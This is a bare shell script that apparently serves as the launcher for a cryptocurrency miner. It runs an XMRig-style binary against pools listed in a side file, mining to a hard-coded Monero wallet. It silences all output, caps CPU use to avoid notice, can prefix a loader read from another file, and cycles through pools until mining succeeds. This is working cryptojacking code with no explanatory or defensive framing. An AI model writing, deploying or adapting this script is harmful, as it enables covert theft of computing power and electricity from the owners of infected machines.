#!/bin/sh
D=$(cd "$(dirname "$0")" && pwd)
X="$D/x"
[ -s "$D/ld.txt" ] && X="$(cat "$D/ld.txt") $D/x"
while :; do
 while read -r H P F; do
  [ -n "$P" ] || continue
  : > "$D/m.log"
  $X --donate-level 1 -o "$H:$P" -u 48LcctreDeV7LSrgnEydz2fAg1h5Act2eXnpuHS7fZxuaFfX535q5CkUhSKoDbFo9HEWfx88SHpCLZ6wDkgxE5Y2BXAMRRn -p d14 -k --no-color --retries 2 --retry-pause 5 --keepalive --cpu-max-threads-hint 60 --log-file="$D/m.log" $F >/dev/null 2>&1 &
  XP=$!
  i=0
  ok=0
  while [ "$i" -lt 12 ]; do
    sleep 5
    kill -0 "$XP" 2>/dev/null || break
    grep -qaE 'accepted|new job|speed' "$D/m.log" 2>/dev/null && { ok=1; break; }
    i=$((i+1))
  done
  [ "$ok" = 1 ] && { wait "$XP" 2>/dev/null; exit 0; }
  kill "$XP" 2>/dev/null
  wait "$XP" 2>/dev/null
  sleep 2
 done < "$D/p.txt"
 sleep 90
done
